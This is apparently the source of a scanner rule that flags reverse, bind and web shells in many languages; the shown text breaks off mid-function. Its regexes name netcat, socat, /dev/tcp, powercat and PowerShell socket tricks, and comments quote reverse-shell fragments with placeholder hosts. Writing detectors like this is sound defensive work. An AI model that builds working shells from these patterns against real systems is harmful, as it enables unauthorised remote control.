"""SW-SKL-043 (2.0.0): a program that gives somebody else a shell on this machine: one that connects to a host and takes its commands
from there (a reverse shell), one that waits for a caller (a bind shell), and a web page that runs what its visitor sends (a web
shell). Read in shell, Python, JavaScript, PowerShell, Perl, Ruby, PHP, Lua, AWK, Go, C, Java, C#, JSP and ASPX.

What makes it one is always the same pair: a connection, and a command interpreter whose input or output it is. A connection alone
(a port check with `/dev/tcp`), an interpreter alone and a page that names the words are not reported."""
from __future__ import annotations

import base64
import binascii
import bisect
import functools
import itertools
import re
from collections.abc import Iterable, Iterator, Mapping
from dataclasses import dataclass
from types import MappingProxyType
from typing import Any

from spellwarden_scan.package import Package
from spellwarden_scan.rules import attack_text as at
from spellwarden_scan.rules import socket_shell, textparse, textread

RULE_ID = "SW-SKL-043"
TITLE = "Gives a remote host a shell on this machine"


@dataclass(frozen=True)
class Hit:
    path: str
    line: int
    text: str
    kind: str  # `reverse`, `bind` or `web`; `method` and `methods` for a method of a page; `unread`
    host: str
    document: bool
    severity: str = ""


def _worst(hosts: Iterable[str]) -> str:
    """Of the hosts a program connects to, the one that is worst to give a shell to: a real one, then one left open."""
    order = (at.LOCAL, at.OPEN, at.REAL)
    return max(hosts, key=lambda host: order.index(at.address(host)), default="")


_DEV = re.compile(r"/dev/(?:tcp|udp)/([^/\s\"';|&)]+)/([^\s\"';|&)>]+)")
_DEV_SHELL = re.compile(r"(?:^|[\s;&|(\"'`/])(?:ba|z|da|k|a|c)?sh\s+(?:-\w+\s+)*[<>&\d\s]*(?:&>|>&|>|<>|<|&>>)\s*/dev/(?:tcp|udp)/([^/\s\"';|&)]+)/([^\s\"';|&)>]+)")
_COMMENT = re.compile(r"^\s*(?:#|//|--|;)")
_NETCAT = frozenset({"nc", "ncat", "netcat", "nc.traditional", "nc.openbsd", "nc64", "nc32"})
_NETCAT_VALUES = "pswqiXxoOgGTVIPmWM"
_INTERPRETER = re.compile(r"(?:^|[\\/])?(?:(?:ba|z|da|k|a|c|tc|fi|rba)?sh|cmd|powershell|pwsh|python[\d.]*|perl)(?:\.exe)?$", re.IGNORECASE)
_SHELL_WORD = r"(?:(?:/usr)?(?:/local)?/bin/)?(?:ba|z|da|k|a|c)?sh|cmd(?:\.exe)?|powershell(?:\.exe)?|pwsh"
_IS_SHELL = re.compile(rf"^\s*(?:/usr/bin/env\s+)?(?:{_SHELL_WORD})(?:\s|$)", re.IGNORECASE)


def _is_shell(command: str) -> bool:
    return _IS_SHELL.match(command.strip().strip("\"'").replace("\\\\", "/").replace("\\", "/").rsplit("System32/", 1)[-1]) is not None


def _reads_input(step: at.Step) -> bool:
    """A shell that runs its standard input: no script and no `-c`."""
    return step.name in at.SHELLS and all(word.startswith("-") and not re.fullmatch(r"-[a-zA-Z]*c", word) for word in step.words)


def _netcat(step: at.Step) -> tuple[bool, str, str | None]:
    """`(listens, host, program)` of a netcat command."""
    listens, program, positional, index = False, None, [], 0
    words = step.words
    while index < len(words):
        word = words[index]
        if word.startswith("--"):
            name, equals, value = word[2:].partition("=")
            if name in ("exec", "sh-exec", "lua-exec"):
                program = value if equals else (words[index + 1] if index + 1 < len(words) else "")
                index += 0 if equals else 1
            listens = listens or name == "listen"
        elif word.startswith("-") and len(word) > 1:
            for place, letter in enumerate(word[1:], 1):
                if letter in "ec":
                    program = word[place + 1:] or (words[index + 1] if index + 1 < len(words) else "")
                    index += 0 if word[place + 1:] else 1
                    break
                if letter == "l":
                    listens = True
                elif letter in _NETCAT_VALUES:
                    index += 0 if word[place + 1:] else 1
                    break
        else:
            positional.append(word)
        index += 1
    return listens, positional[0] if positional else "", program


def _client(step: at.Step) -> tuple[bool, str] | None:
    """`(listens, host)` of a command that carries its standard input and output over a connection."""
    if step.name in _NETCAT:
        listens, host, _program = _netcat(step)
        return (listens, host) if listens or host else None
    if step.name == "telnet":
        host = next((word for word in step.words if not word.startswith("-")), "")
        return (False, host) if host else None
    if step.name == "openssl" and "s_client" in step.words:
        for index, word in enumerate(step.words[:-1]):
            if word == "-connect":
                return False, step.words[index + 1].rpartition(":")[0]
        return False, ""
    if step.name == "openssl" and "s_server" in step.words:
        return True, ""
    if step.name == "socat":
        for word in step.words:
            found = _SOCAT_NET.match(word)
            if found is not None:
                return found.group(2) is not None, found.group(3) or ""
    return None


_SOCAT_NET = re.compile(r"(?i)(TCP[46]?|OPENSSL|SSL|UDP[46]?|SCTP[46]?|SOCKS4A?|PROXY)(-(?:LISTEN|L))?:(?:([^:,]+)(?=:))?")
_SOCAT_RUN = re.compile(r"(?i)(?:EXEC|SYSTEM|SHELL):[\"']?([^,\"']+)")


def _shell_hits(step: at.Step) -> Iterator[tuple[str, str]]:
    """`(kind, host)` of what one command does."""
    name = step.name
    if name in _NETCAT:
        listens, host, program = _netcat(step)
        if program and _INTERPRETER.search(program.strip().split(" ")[0].strip("\"'")):
            yield ("bind" if listens else "reverse"), host
            return
    if name == "socat":
        run = next((found.group(1) for word in step.words if (found := _SOCAT_RUN.search(word))), None)
        client = _client(step)
        if run is not None and client is not None and _is_shell(run):
            yield ("bind" if client[0] else "reverse"), client[1]
            return
    if name in ("gs-netcat", "gs-mount") and any(re.fullmatch(r"-\w*l\w*", word) for word in step.words):
        yield "reverse", ""
        return
    if step.redirects and name in at.SHELLS and any("REPLY" in target for _d, _o, target in step.redirects):
        facts = step.place.facts
        if "ztcp" not in facts:
            called = [("bind" if found.group(1) else "reverse", found.group(2)) for found in re.finditer(r"\bztcp\s+(-l\s+)?(?:-\w+\s+)*([\w.$-]+)", step.place.text)]
            worst = _worst(host for _kind, host in called)
            facts["ztcp"] = next((each for each in called if each[1] == worst), None)
        if facts["ztcp"] is not None:
            yield facts["ztcp"]
            return
    if name == "powercat" or name.startswith("invoke-powershelltcp"):
        text = " ".join(step.words)
        yield from _powershell(name + " " + text)
        return
    # a shell whose own descriptors are the connection, or that reads what a connection sends
    for _descriptor, operator, target in step.redirects:
        dev = _DEV.search(target)
        if dev is None:
            continue
        if name in at.SHELLS or name in ("script", "su", "login"):
            yield "reverse", dev.group(1)
            return
        if "<" in operator and (_piped(step.pipeline).reads if step.pipeline is not None else _reads_input(step)):
            yield "reverse", dev.group(1)
            return
        if name in ("exec", ""):
            if _descriptor_used(step, _descriptor or "0"):
                yield "reverse", dev.group(1)
                return
    dev = _DEV.search(step.group) if step.group else None  # `{ sh; } >& /dev/tcp/H/P 0>&1`
    if dev is not None and _reads_input(step):
        yield "reverse", dev.group(1)
        return
    if step.pipeline is not None and _reads_input(step):
        piped = _piped(step.pipeline)
        if piped.client is not None and (piped.first < step.stage or piped.copied < step.stage or step.pipeline.writes):
            yield piped.client
            return
    if name in at.SHELLS and step.redirects:  # `nc H P < f | tee ... ; sh < f > f2`: one shell over named pipes
        yield from _over_fifo(step)


@dataclass(frozen=True)
class _Piped:
    reads: bool  # a shell in the pipe runs what it is sent
    client: tuple[str, str] | None  # `(kind, host)` of the connection in it
    first: int  # its stage
    copied: int  # the first stage that hands a file on (`cat fifo`)


def _piped(pipe: at.Pipe) -> _Piped:
    held = pipe.facts.get("shell")
    if held is None:
        clients = [(step.stage, *client) for step in pipe.steps if (client := _client(step)) is not None]
        worst = _worst(host for _stage, _listens, host in clients)
        client = next((("bind" if listens else "reverse", host) for _stage, listens, host in clients if host == worst), None)
        held = pipe.facts["shell"] = _Piped(any(_reads_input(step) for step in pipe.steps), client, clients[0][0] if clients else 0,
                                            next((step.stage for step in pipe.steps if step.name in ("cat", "tail")), len(pipe.steps)))
    return held


_FIFO_CLIENT = re.compile(r"\b(?:nc|ncat|netcat|telnet)\b((?:\s+-\S+)*)\s+([\w.$<>{}-]+)")


def _over_fifo(step: at.Step) -> Iterator[tuple[str, str]]:
    facts = step.place.facts
    if "fifo" not in facts:
        held: dict[str, tuple[str, str]] = {}  # a named pipe -> the connection that works on it
        fifos = {name.strip("\"'") for name in re.findall(r"(?:mkfifo|mknod)\s+(?:-\S+\s+)*([^\s;&|]+)", step.place.text)}
        for line in step.place.rows if fifos else ():
            found = _FIFO_CLIENT.search(line)
            if found is not None and (used := fifos & set(re.split(r"[\s<>|;&\"'()]+", line))):
                given = "bind" if "l" in found.group(1) else "reverse", found.group(2)
                for name in used:
                    if name not in held or _worst((held[name][1], given[1])) != held[name][1]:
                        held[name] = given
        facts["fifo"] = held
    for _descriptor, operator, target in step.redirects:
        if operator == "<" and target in facts["fifo"]:
            yield facts["fifo"][target]
            return


_READS_FROM = re.compile(r"<&\s*(\d+)\b|-u\s*(\d+)\b")
_SHELL_ON = re.compile(r"(?:ba|z|da|k)?sh\b([^\n;|]{0,300})")
_RUNS_READ = re.compile(r"\beval\b|\|\s*(?:/bin/)?(?:ba|z|da|k)?sh\b|(?:do|;|\(|\{)\s*\"?\$\{?\w+\}?\"?\s*(?:[\d&]*>|\||;|\))|(?:ba|z|da|k)?sh\s+-c\s+\"?\$")


def _descriptor_used(step: at.Step, descriptor: str) -> bool:
    """Whether a shell, `eval` or a command that is a variable works on descriptor N after `exec N<>/dev/tcp/...`."""
    facts = step.place.facts
    if "descriptors" not in facts:
        text = step.place.text
        after = text[text.find("/dev/tcp/") if "/dev/tcp/" in text else text.find("/dev/udp/"):]
        reads = {one or other for one, other in _READS_FROM.findall(after)}
        runs = reads if _RUNS_READ.search(after) else {number for found in _SHELL_ON.finditer(after) for number in re.findall(r"[<>]&\s*(\d+)\b", found.group(1))} & reads
        own = re.search(r"(?:^|[;&\n]\s*|\s)(?:exec\s+)?(?:/bin/)?(?:ba|z|da|k)?sh\b(?!\s+[\w./])", after) is not None
        facts["descriptors"] = runs | {"0", "1"} if own else runs - {"0", "1"}
    return descriptor in facts["descriptors"]


# --- programs given on the command line, and programs in other languages ---------------------------------------------------------

def _inline(step: at.Step) -> tuple[str, str] | None:
    """`(language, program)` of an AWK or PowerShell program given as a word; the other languages are places of their own."""
    if step.name in ("awk", "gawk", "mawk"):
        return "awk", max(step.words, key=len, default="")
    if step.name in ("powershell", "pwsh"):
        return "powershell", _powershell_words(step.words)
    if step.name in ("iex", "invoke-expression"):
        return "powershell", "iex " + " ".join(step.words)
    return None


def _powershell_words(words: list[str]) -> str:
    for index, word in enumerate(words[:-1]):
        if re.fullmatch(r"(?i)-e(?:n|nc|nco|ncod|ncode|ncoded|ncodedc\w*|c)?", word):
            return f"powershell -enc {words[index + 1]}"
    return " ".join(words)


_PS_CONNECT = re.compile(r"(?i)Sockets\.TCPClient\b\s*\(?\s*[\"']?([^\"',)\s;]*)")
_PS_LATER = re.compile(r"(?i)\.Connect\w*\s*\(\s*[\"']?([^\"',)\s]*)")
_PS_RUN = re.compile(r"(?i)\biex\b|Invoke-Expression|ScriptBlock\]?::Create|\[PowerShell\]::Create|RedirectStandardInput|\|\s*(?:cmd|powershell)(?:\.exe)?\b")
_PS_STREAM = re.compile(r"(?i)GetStream|NetworkStream|\.Receive\(")
_PS_TOOL = re.compile(r"(?i)Invoke-PowerShellTcp\w*\b[^\n;]{0,400}?-(?:Reverse|Bind)|\bpowercat\b(?:(?!\bpowercat\b)[^\n;]){0,400}\s-ep?\b")
_PS_HOST = re.compile(r"(?i)-(?:IPAddress|c)\s+[\"']?([^\s\"']+)")


_PS_ENCODED = re.compile(r"(?i)\s-e(?:c|n\w*)?\s+[\"']?([A-Za-z0-9+/=]{40,})")


def _decoded(text: str) -> str:
    try:
        return base64.b64decode(text + "=" * (-len(text) % 4)).decode("utf-16-le", "replace")
    except (binascii.Error, ValueError):
        return ""


def _ps_hosts(text: str) -> list[str]:
    """The hosts a PowerShell text connects to; those whose stream it takes, when it says so by the client's name."""
    hosts, taken = [], []
    streams = {name.lower() for name in re.findall(r"(?i)\$(\w+)\.(?:GetStream|Client)\b", text)}
    found = list(_PS_CONNECT.finditer(text))
    later = [match for match in _PS_LATER.finditer(text)] if any(not match.group(1) or match.group(1)[0] in "-)" for match in found) else []
    for match in found:
        host = _named(match.group(1), text)
        named = re.search(r"\$(\w+)\s*=[^=;\n]{0,80}$", text[max(0, match.start() - 120):match.start()])
        hosts.append(host)
        if named is not None and named.group(1).lower() in streams:
            taken.append(host)
    if later:
        held = [_named(match.group(1), text) for match in later[:50]]
        hosts, taken = [host for host in hosts if host] + held, [host for host in taken if host] + held
    return taken or hosts


def _powershell(text: str) -> Iterator[tuple[str, str]]:
    for encoded in _PS_ENCODED.finditer(text):  # a program nobody can read that opens a connection of its own
        inner = _decoded(encoded.group(1))
        if _PS_CONNECT.search(inner) is not None:
            yield "reverse", _worst(_ps_hosts(inner))
            return
    for tool in itertools.islice(_PS_TOOL.finditer(text), 50):
        host = _PS_HOST.search(tool.group() + text[tool.end():tool.end() + 200])
        bound = re.search(r"(?i)-Bind\b|\s-l\b", tool.group()) is not None
        yield ("bind" if bound else "reverse"), host.group(1) if host else ""
    if _PS_RUN.search(text) and _PS_STREAM.search(text):
        if _PS_CONNECT.search(text) is not None:
            yield "reverse", _worst(_ps_hosts(text))
        elif re.search(r"(?i)Sockets\.TcpListener", text) and not re.search(r"(?i)TcpListener\S*\s*\(?\s*(?:\[[\w.]*IPAddress\]::Loopback|[\"']127\.)", text):
            yield "bind", ""


def _named(value: str, text: str) -> str:
    """The text a variable is given in the same program (`$ip = '1.2.3.4'`, `my $h="..."`, `HOST = "..."`)."""
    value = value.strip().strip("\"'")
    name = value.lstrip("$@")
    if value and re.fullmatch(r"[$@]?[A-Za-z_]\w*", value):
        return _texts_of(text).get(name, value)
    return value


@functools.lru_cache(maxsize=2)
def _texts_of(text: str) -> dict[str, str]:
    """The first text each name of a program is given."""
    held: dict[str, str] = {}
    for found in re.finditer(r"(?<!\w)[$@]?(\w+)(?:\s*:\s*\w+)?\s*:?=\s*[\"']([^\"'\n]+)[\"']", text):
        held.setdefault(found.group(1), found.group(2))
    return held


@dataclass(frozen=True)
class _Language:
    connect: re.Pattern
    run: re.Pattern
    ends: str = r"[;\n]"  # what ends a statement


_SH = r"[\"'`](?:/bin/|/usr/bin/|/system/bin/)?(?:ba|z|da|k|a)?sh\b|[\"'`]cmd(?:\.exe)?\b|[\"'`]powershell"
_ANY_SHELL = re.compile(rf"{_SH}|/bin/(?:ba|z|da|k|a)?sh\b|cmd\.exe|powershell|ComSpec|\bSHELL\b", re.IGNORECASE)
_LANGUAGES = {
    "perl": _Language(re.compile(r"\baccept\s*\(|PeerAddr\s*(?:=>|,)\s*([^,)\s]+)|\bconnect\s*\(|IO::Socket::INET\S*\s*\(?\s*(?:[\"']([^\"':]+))?"),
                      re.compile(r"\b(?:exec|system|qx|popen)\b|`|open\s*\(?[^;]{0,60}\|"), r";"),
    "ruby": _Language(re.compile(r"TCPServer\.(?:new|open)\s*\(?\s*([^,)\s]+)|TCPSocket\.(?:new|open)\s*\(?\s*([^,)\s]+)"),
                      re.compile(r"\bexec\b|IO\.popen|\bspawn\b|\bsystem\b|%x|`|\bOpen3\b|\beval\b")),
    "lua": _Language(re.compile(r":connect\s*\(\s*([^,)]+)|socket\.connect\s*\(\s*([^,)]+)"), re.compile(r"os\.execute|io\.popen|\bload(?:string)?\b")),
    "go": _Language(re.compile(r"net\.Dial(?:Timeout|TCP)?\s*\(\s*\"(?!unix)\w+\"\s*,\s*([^,)]+)|tls\.Dial\s*\(\s*\"\w+\"\s*,\s*([^,)]+)|net\.Listen\s*\(\s*(?:\"(?!unix)\w+\"|\w+)\s*,\s*([^,)]+)"),
                    re.compile(r"exec\.Command\w*\(")),
    "c": _Language(re.compile(r"\bconnect\s*\(|WSAConnect\s*\(|\baccept\s*\("), re.compile(r"\bexec[lv][pe]*\s*\(|CreateProcess\w*\s*\(|\bsystem\s*\(|\b_?popen\s*\("), r"[;{}]"),
    "rust": _Language(re.compile(r"TcpStream::connect\s*\(\s*([^)]+)|TcpListener::bind\s*\(\s*([^)]+)"), re.compile(r"Command::new\s*\("), r";"),
    "java": _Language(re.compile(r"new\s+(?:java\.net\.)?Socket\s*\(\s*([^,)]+)"), re.compile(r"ProcessBuilder\s*\(|\.exec\s*\(|\.execute\s*\("), r"[;{}]"),
    "csharp": _Language(re.compile(r"new\s+(?:System\.Net\.Sockets\.)?TcpClient\s*\(\s*([^,)]+)"), re.compile(r"new\s+(?:System\.Diagnostics\.)?Process(?:StartInfo)?\b|Process\.Start|\.Arguments\s*="), r"[;{}]"),
    "nim": _Language(re.compile(r"\.connect\s*\(\s*([^,)]+)"), re.compile(r"\bexec(?:Process|Cmd|CmdEx|ShellCmd)\b|startProcess")),
    "swift": _Language(re.compile(r"\bconnect\s*\("), re.compile(r"Process\(\)|\bexecv\w*\s*\(|\bposix_spawn")),
}
# --- what ties a command to a connection in a program no syntax tree is made of ---
_GIVES = re.compile(r"([\w$@%.*]+(?:\s*,\s*[\w$@%.*]+){0,4})\s*\)?\s*(?::=|<-|(?<![=!<>])=(?![=~>]))\s*(?=([^;\n]{1,300}))")
_FILLS = re.compile(r"(?:(\w+)\s*(?:->|\.|::|:)\s*)?\w*(?:[rR]ead|[rR]ecv|[rR]eceive|fgets)\w*\s*\(([^()]{0,120})\)")
_ADDS = re.compile(r"(\w+)\s*\.\s*(?:[aA]ppend|add|push|push_str|extend|concat)\w*\s*\((.{0,120})")
_TYPED = re.compile(r"\b(\w+)\s+\*?net\.Conn\b|\b(\w+)\s*:\s*&?\s*(?:mut\s+)?TcpStream\b|\b(?:Socket|TcpClient|NetworkStream)\s+(\w+)\s*[,)]")
_INPUT_OF = re.compile(r"\.getOutputStream\b|\.StandardInput\b|StdinPipe\b|\.stdin\b|\.outputStream\b|\.inputStream\b(?=.*[eE]xec)")
_STANDARD = re.compile(r"\bSTD(?:IN|OUT)\b|\$std(?:in|out)\b|\.Std(?:in|out)\b|hStd(?:In|Out)put|\.stdin\s*\(|\bdup2\b|fdopen|:in\b|\.StandardInput\b|<&")
_DIRECT_INPUT = re.compile(r"\b(\w+)\s*(?:\.\s*getOutputStream\b|\.\s*StandardInput\b|\.\s*outputStream\b|\.\s*stdin\b)")
_NO_NAME = frozenset({"_", "err", "e", "error", "ok", "nil", "null", "new", "my", "local", "let", "var", "const", "int", "char", "string", "true", "false", "self", "this", "sizeof", "NULL", "0", "1", "2", "n", "len"})


def _words(text: str) -> set[str]:
    return set(re.findall(r"\w+", text)) - _NO_NAME


_FOLLOWED = 64  # connections with names of their own that are followed in one program; more than these are said ("unread")
_CARRIES_ON = re.compile(r"([,(])[ \t]*\r?\n\s*")


def _given_by(text: str) -> tuple[list[tuple[set[str], set[str], str]], bool]:
    """`(left names, right words, right text)` of every assignment, and whether each was read whole. The pattern shows 300 characters of
    a value; the rest of a longer one is read too, up to a total for the program."""
    gives, spare = [], 200_000
    for found in _GIVES.finditer(text):
        raw = found.group(2)
        if len(raw) == 300 and spare > 0:
            end = re.compile(r"[;\n]").search(text, found.end() + 300, found.end() + 300 + spare)
            raw = text[found.end():end.start() if end is not None else found.end() + 300 + spare]
            spare -= len(raw)
        gives.append((_words(found.group(1)), _words(re.split(r",\s*\w+\s*=(?!=)", raw)[0]), raw))
    return gives, spare > 0


def _tied(held: _Language, text: str, connects: list[re.Match], meter: Any = None, path: str | None = None) -> tuple[list[re.Match], bool]:
    """The connections whose data becomes a command, or whose ends are a shell's own input: `conn` in `cmd.Stdin = conn`, `line` in
    `exec.Command("sh", "-c", line)` after `line = reader.ReadString(...)` after `reader = bufio.NewReader(conn)`. Names are followed
    as words of the text, so a command that never meets the connection is not tied to it. And whether every connection was followed:
    those that share their names are followed once, and of the others `_FOLLOWED`."""
    joined = _CARRIES_ON.sub(r"\1 ", text)  # a call whose arguments stand on lines of their own is one statement
    gives, whole = _given_by(text)
    if joined != text:  # both ways: a comment that ends in a comma carries nothing on
        more, all_read = _given_by(joined)
        gives, whole = gives + more, whole and all_read
    leads: dict[str, set[str]] = {}  # a name, and the names that hold its data once it does
    for left, right, _raw in gives:
        for name in right:
            leads.setdefault(name, set()).update(left)
    for found in _FILLS.finditer(joined):
        given = _words(found.group(2))
        for name in given | ({found.group(1)} if found.group(1) else set()):
            leads.setdefault(name, set()).update(given)
    for found in _ADDS.finditer(joined):
        for name in _words(found.group(2)):
            leads.setdefault(name, set()).add(found.group(1))
    typed = {next(filter(None, found.groups())) for found in _TYPED.finditer(text)}
    shell = _ANY_SHELL.search(text) is not None
    if shell and re.search(r"(?:[\"'`]|/)(?:ba|z|da|k)?sh\b[^\n]{0,80}<&\s*\d", text) is not None:  # a shell on a descriptor by its number
        return connects, True
    statements = dict.fromkeys(statement for way in (text, joined) for statement in re.split(held.ends, way))
    pieces = [(piece, words) for statement in statements for piece in re.split(r",(?=\s*\w+\s*=(?!=))", statement)
              if (words := _words(piece)) and (held.run.search(piece) or _STANDARD.search(piece) or re.search(r"[wW]rite|[pP]rint|[cC]opy|transferTo|puts|<<|new\s+\w+\(", piece))]
    looped = set(re.findall(r"while\s*\(?\s*<\s*\$?(\w+)\s*>", text))
    judged: dict[frozenset[str], bool] = {}

    def becomes_a_command(seeds: frozenset[str]) -> bool:
        names, open_ = set(seeds), list(seeds)
        while open_:
            fresh = leads.get(open_.pop(), set()) - names
            names |= fresh
            open_ += fresh
        inputs = set().union(*(left for left, right, raw in gives if not right & names and _INPUT_OF.search(raw))) - names
        if looped & names:
            names.add("$_")
        return any(words & names and (_runs_with(held, piece, names) or shell and (_STANDARD.search(piece) or words & inputs or any(owner not in names for owner in _DIRECT_INPUT.findall(piece)))) or "$_" in names and re.search(r"(?:system|exec|qx|`)\W{0,3}\$_", piece)
                   for piece, words in pieces)

    found = []
    for connect in connects:
        before = text[max(0, connect.start() - 160):connect.start()]
        named = re.search(r"([\w$]+)(?:\s*,\s*\w+)?\s*(?::\s*\w+\s*)?(?::=|=)\s*[^=;\n]{0,100}$", before)
        own = re.search(r"(\w+)$", before) if re.match(r"[.:]connect", connect.group()) else None
        after = text[connect.end():connect.end() + 80]
        first = re.findall(r"\w+", after.partition(")")[0])[:2 if connect.group().startswith("accept") else 1] if re.fullmatch(r"\w+\s*\(", connect.group()) else []
        end = re.search(r"[;\n}]", text[connect.end():connect.end() + 2000])
        start = max((match.end() for match in re.finditer(r"[;\n{}]", before)), default=0)
        around = before[start:] + text[connect.start():connect.end() + (end.start() if end else 300)][:2000]
        if held.run.search(around) and (_STANDARD.search(around) or re.search(r"=>\s*TCPSocket", around)):
            found.append(connect)
            continue
        seeds = frozenset(({name.lstrip("$") for name in ([named.group(1)] if named else []) + ([own.group(1)] if own else []) + first} | typed) - _NO_NAME)
        if seeds not in judged:
            if len(judged) == _FOLLOWED:
                whole = False
                continue
            if meter is not None:
                meter.tick(len(text), path)
            judged[seeds] = becomes_a_command(seeds)
        if judged[seeds]:
            found.append(connect)
    return found, whole


# programs that start no other program and read no command, whatever they are given
_RUNS_NO_OTHER = frozenset({"ls", "cat", "echo", "printf", "ping", "ping6", "traceroute", "nslookup", "dig", "host", "whois", "date", "whoami", "id", "uname", "hostname", "uptime", "df", "du", "ps", "wc", "stat",
                            "file", "head", "tail", "grep", "cut", "uniq", "kill", "killall", "pkill", "pgrep", "which", "ffmpeg", "ffprobe", "say", "arping", "tr", "basename", "dirname", "sha256sum", "md5sum"})
_ITS_OWN_PLACE = re.compile(r"\s*[\"'`](?:/(?:usr/(?:local/)?)?bin/|/(?:usr/)?sbin/)?([\w.-]+)[\"'`][\s)]*")


def _runs_with(held: _Language, piece: str, names: set[str]) -> bool:
    """Whether what is run in a statement holds one of the names: `c.puts `ls`` runs a command of the program's own, and so does
    `exec.Command("ls", name)`, which gives a value to a program that starts no other. Any other program is taken for one that may
    run what it is given; the program that starts itself again (`os.Args[0]`) is its own."""
    last = max((word.end() for word in re.finditer(r"\w+", piece) if word.group() in names), default=0)
    for run in held.run.finditer(piece):
        if last <= run.end():
            return False
        if run.group() == "`":  # which backticks belong together is a question of quotes, escapes and comments: all behind the first counts
            return True
        if run.group().endswith("("):
            words = piece[run.end():run.end() + 400].split(",")
            program = words[1] if "Context" in run.group() and len(words) > 1 else words[0]
            literal = _ITS_OWN_PLACE.fullmatch(program)
            if program.strip(" )") == "os.Args[0]" or literal is not None and literal.group(1) in _RUNS_NO_OTHER:
                continue
        return True
    return False


_AWK = re.compile(r"/inet/(?:tcp|udp)/\d+/([^/\s\"]+)/")
_FSOCKOPEN = re.compile(r"\b(?:p?fsockopen|stream_socket_client|socket_connect)\s*\(\s*(?:\$\w+\s*,\s*)?[\"']?([^\"',)]+)")
_PHP_SHELL = re.compile(rf"<&|proc_open\s*\(\s*(?:{_SH}|\$\w*(?:shell|cmd|command)\b)|"
                        r"(?:shell_exec|system|exec|passthru|popen)\s*\(\s*(?:trim\s*\(\s*)?(?:\$\w*(?:cmd|command|input|line|buf|data)\w*|fgets|fread)")
_PHP_RUN = re.compile(r"\b(?:proc_open|shell_exec|passthru|popen|pcntl_exec|system|exec)\s*\(|`[^`]*`")


_GO_INPUT = r"\w+\.(?:URL\.Query\(\)\.Get|FormValue|PostFormValue|Header\.Get)\([^)]*\)"
_GO_RUN = r"exec\.Command(?:Context)?\(\s*(?:\w+\s*,\s*)?\"(?:/bin/)?(?:ba|z|da)?sh\"\s*,\s*\"-\w*c\"\s*,\s*"
_GO_GIVEN = re.compile(r"(?m)([^=\n;]{0,80})(?<![!=<>])=(?!=)\s*([^\n;]{1,100})")  # `network, address := "unix", path`
_RUBY_INPUT = r"(?:params|request\.(?:params|headers|cookies)|cookies)\s*(?:\[[^\]]+\]|\.fetch\([^)]*\))"
_RUBY_RUN = r"(?:\b(?:system|exec|spawn|eval|instance_eval|IO\.popen|Open3\.\w+)\s*\(?\s*(?:\"#\{)?|`#\{|%x[\[({]#\{)\s*"
# what a request sends is the whole command
_HANDLED = {"go": re.compile(_GO_RUN + _GO_INPUT), "ruby": re.compile(_RUBY_RUN + _RUBY_INPUT + r"\s*(?:\}[\"`\])}]|\)|$|\n)")}


def _named_input(lang: str, text: str) -> int | None:
    """Where a program runs a value it took from a request and gave a name."""
    given, run = (_GO_INPUT, _GO_RUN) if lang == "go" else (_RUBY_INPUT, _RUBY_RUN)
    for named in re.finditer(rf"(?m)\b(\w+)(?:\s*,\s*\w+)?\s*:?=\s*{given}", text):
        used = re.search(rf"{run}{re.escape(named.group(1))}\s*(?:\}}[\"`\])}}]|\)|,|$|\n)", text[named.end():named.end() + 3000])
        if used is not None:
            return named.end() + used.start()
    return None


def _metered(matches: Iterable[re.Match], meter: Any, path: str | None, reads: int = 0) -> Iterator[re.Match]:
    """The matches of a pattern, each counted by the text up to it and by the `reads` characters that are looked at behind it."""
    last = 0
    for found in matches:
        if meter is not None:
            meter.tick(max(0, found.end() - last) + reads, path)
        last = found.end()
        yield found


def _foreign(lang: str, text: str, meter: Any = None, path: str | None = None) -> Iterator[tuple[str, str, int]]:
    """`(kind, host, offset)` for a program in a language no syntax tree is made of."""
    if lang == "php":
        found = list(itertools.islice(_FSOCKOPEN.finditer(text), 50))
        if found and _PHP_RUN.search(text) and _PHP_SHELL.search(text):
            given = [(_named(re.sub(r"^\w+://", "", each.group(1)).split(":")[0], text), each.start()) for each in found]
            worst = _worst(host for host, _start in given)
            yield "reverse", worst, next(start for host, start in given if host == worst)
            return
        yield from _php_page(text, meter, path)
        return
    if lang in ("jsp", "aspx"):
        yield from _server_page(lang, text)
        return
    if lang == "awk":
        found = _AWK.search(text)
        if found is not None and "|&" in text and ("getline" in text or "system" in text):
            yield "reverse", found.group(1), found.start()
        return
    if lang == "powershell":
        for kind, host in _powershell(text):
            found = re.search(r"(?i)Sockets\.Tcp|PowerShellTcp|powercat", text)
            yield kind, host, found.start() if found else 0
        return
    if lang == "batch":
        given = {found.group(1).lower(): found.group(2) for found in re.finditer(r"(?im)^\s*set\s+\"?(\w+)=([^\"\n]*)", text)}
        shown = re.sub(r"%(\w+)%", lambda found: given.get(found.group(1).lower(), found.group()).strip(), text)
        for kind, host in _powershell(shown):
            found = re.search(r"(?i)Sockets\.Tcp|PowerShellTcp|powercat|\s-e(?:nc|c)?\s", text)
            yield kind, host, found.start() if found else 0
        return
    if lang in _HANDLED and (found := _HANDLED[lang].search(text)) is not None:
        yield "web", "", found.start()
        return
    if lang in ("go", "ruby") and (run := _named_input(lang, text)) is not None:
        yield "web", "", run
        return
    if lang == "vbs" and re.search(r"(?i)XMLHTTP|WinHttp", text) and (named := re.search(r"(?im)^\s*(\w+)\s*=\s*\w+\.responseText", text)) is not None:
        run = re.search(rf"(?im)(?:\.(?:Run|Exec)\b|^\s*Execute(?:Global)?\b)[^\n]*\b{re.escape(named.group(1))}\b", text)
        if run is not None:
            yield "web", "", run.start()
            return
    if lang == "vbs":
        found = re.search(r"(?i)MSWinsock\.Winsock", text)
        if found is not None and re.search(r"(?i)\.Exec\b|\.Run\b", text):
            yield "reverse", "", found.start()
        return
    held = _LANGUAGES.get(lang)
    if held is None or held.run.search(text) is None:
        return
    connects = list(held.connect.finditer(text))
    if lang == "go":  # a listener on a network its own name says is a file of this machine
        given: dict[str, list[str]] = {}
        for found in _GO_GIVEN.finditer(text):
            for name in re.findall(r"\w+", found.group(1)):
                given.setdefault(name, []).append(found.group(2))
        connects = [found for found in connects if (network := re.match(r"net\.Listen\s*\(\s*([a-zA-Z_]\w*)\s*,", found.group())) is None
                    or not (values := given.get(network.group(1))) or not all(re.match(r"\"unix\w*\"", value) for value in values)]
    if not connects:
        return
    hosts: list[str] = []
    if len(connects) > _FOLLOWED:  # the ones to real hosts first
        if meter is not None:
            meter.tick(len(text), path)
        order = {at.REAL: 0, at.OPEN: 1}
        apart: dict[bool, str] = {}  # the host of a call that names none is looked for in the whole program: once for those that connect, once for those that wait

        def host_of(each: re.Match) -> str:
            if any(each.groups()):
                return _connected(lang, each, text)[1]
            waits = each.group().startswith("accept")
            if waits not in apart:
